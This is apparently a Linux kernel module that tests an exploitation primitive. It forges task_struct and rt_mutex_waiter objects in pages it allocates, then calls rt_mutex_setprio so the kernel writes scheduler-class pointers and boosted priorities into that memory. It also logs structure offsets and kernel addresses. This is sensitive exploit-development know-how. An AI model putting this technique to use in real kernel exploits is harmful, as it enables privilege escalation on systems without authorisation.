/* Validate the HLK zero-slide "capture" on this kernel.
 *  A) rt_mutex_setprio(fake_task, NULL)   -> kernel writes &rt_sched_class into our page
 *  B) rt_mutex_adjust_prio(fake_task) with a fake pi_waiter
 *     -> pi_task = fake_waiter->task, prio = min(normal_prio, pi_task->prio)  (real walk shape)
 * All offsets come from offsetof() on the very kernel we boot.
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/kallsyms.h>
#include <linux/sched.h>
#include <linux/sched/rt.h>
#include <linux/slab.h>
#include <linux/gfp.h>
#include <linux/mm.h>

static void (*fn_setprio)(struct task_struct *, struct task_struct *);
static void (*fn_adjustpi)(struct task_struct *);
static void *sym_rtcls, *sym_faircls;

static void __init fill_task(struct task_struct *t, unsigned long prev_class, int normal)
{
	atomic_set(&t->usage, 0x100);
	t->cpu = 0; t->on_cpu = 0; t->on_rq = 0;
	t->prio = 0;
	t->normal_prio = normal;
	t->sched_class = (const struct sched_class *)prev_class;
	t->pi_top_task = NULL;
	t->pi_blocked_on = NULL;
	t->pi_waiters.rb_root.rb_node = NULL;
	t->pi_waiters.rb_leftmost = NULL;
}

static int __init cap_init(void)
{
	unsigned long pg, pg2, prev, ft2, w;
	struct task_struct *ft;

	fn_setprio   = (void *)kallsyms_lookup_name("rt_mutex_setprio");
	fn_adjustpi  = (void *)kallsyms_lookup_name("rt_mutex_adjust_prio");
	sym_rtcls    = (void *)kallsyms_lookup_name("rt_sched_class");
	sym_faircls  = (void *)kallsyms_lookup_name("fair_sched_class");
	printk(KERN_ERR "CAPMOD: setprio=%px adjust_prio=%px rt=%px fair=%px\n",
	       fn_setprio, fn_adjustpi, sym_rtcls, sym_faircls);
	if (!fn_setprio || !sym_rtcls)
		return -ENOENT;
	printk(KERN_ERR "CAPMOD: offs usage=%zu cpu=%zu on_rq=%zu prio=%zu normal=%zu class=%zu pilock=%zu piw=%zu pil=%zu\n",
	       offsetof(struct task_struct, usage), offsetof(struct task_struct, cpu),
	       offsetof(struct task_struct, on_rq), offsetof(struct task_struct, prio),
	       offsetof(struct task_struct, normal_prio), offsetof(struct task_struct, sched_class),
	       offsetof(struct task_struct, pi_lock), offsetof(struct task_struct, pi_waiters),
	       offsetof(struct task_struct, pi_blocked_on));

	/* ---- A: pi_task == NULL path (deboost-style), mirrors rt_mutex_adjust_prio
	 *          when the fake task has no pi_waiters */
	pg = __get_free_page(GFP_KERNEL);
	if (!pg) return -ENOMEM;
	memset((void *)pg, 0, PAGE_SIZE);
	ft = (struct task_struct *)pg;
	prev = pg + 0x800;
	fill_task(ft, prev, 50);
	fn_setprio(ft, NULL);
	printk(KERN_ERR "CAPMOD: A after class=%px want_rt=%px prio=%d OK=%d\n",
	       (void *)ft->sched_class, sym_rtcls, ft->prio,
	       (void *)ft->sched_class == sym_rtcls);

	/* ---- B: real-walk shape: fake task owns a lock, its pi_waiters tree holds a
	 *          fake waiter whose ->task is a fake donor with prio 40.
	 *          rt_mutex_adjust_prio(ft) must pick pi_task = donor and boost to 40. */
	pg2 = __get_free_page(GFP_KERNEL);
	if (!pg2) return -ENOMEM;
	memset((void *)pg2, 0, PAGE_SIZE);
	ft   = (struct task_struct *)pg2;
	prev = pg2 + 0x800;
	ft2  = pg2 + 0x400;          /* fake donor task_struct */
	w    = pg2 + 0x600;          /* fake rt_mutex_waiter */
	fill_task(ft, prev, 50);
	fill_task((struct task_struct *)ft2, prev, 120);
	((struct task_struct *)ft2)->prio = 40;   /* donor: rt priority 40 */
	/* waiter: pi_tree_entry self-pointing => RB_EMPTY_NODE() true (dequeue_pi no-op) */
	*(unsigned long *)(w + 0x18) = w + 0x18;
	*(unsigned long *)(w + 0x20) = 0;         /* rb_right  */
	*(unsigned long *)(w + 0x28) = 0;         /* rb_left   */
	*(unsigned long *)(w + 0x30) = ft2;       /* waiter->task = donor */
	ft->pi_waiters.rb_root.rb_node = (void *)(w + 0x18);
	ft->pi_waiters.rb_leftmost     = (void *)(w + 0x18);
	fn_setprio(ft, (struct task_struct *)ft2);  /* what rt_mutex_adjust_prio() does with pi_task = waiter->task */
	printk(KERN_ERR "CAPMOD: B after class=%px want_rt=%px prio=%d pi_top=%px OK=%d\n",
	       (void *)ft->sched_class, sym_rtcls, ft->prio, (void *)ft->pi_top_task,
	       (void *)ft->sched_class == sym_rtcls);
	printk(KERN_ERR "CAPMOD: DONE\n");
	return 0;
}
static void __exit cap_exit(void) { }
module_init(cap_init);
module_exit(cap_exit);
MODULE_LICENSE("GPL");
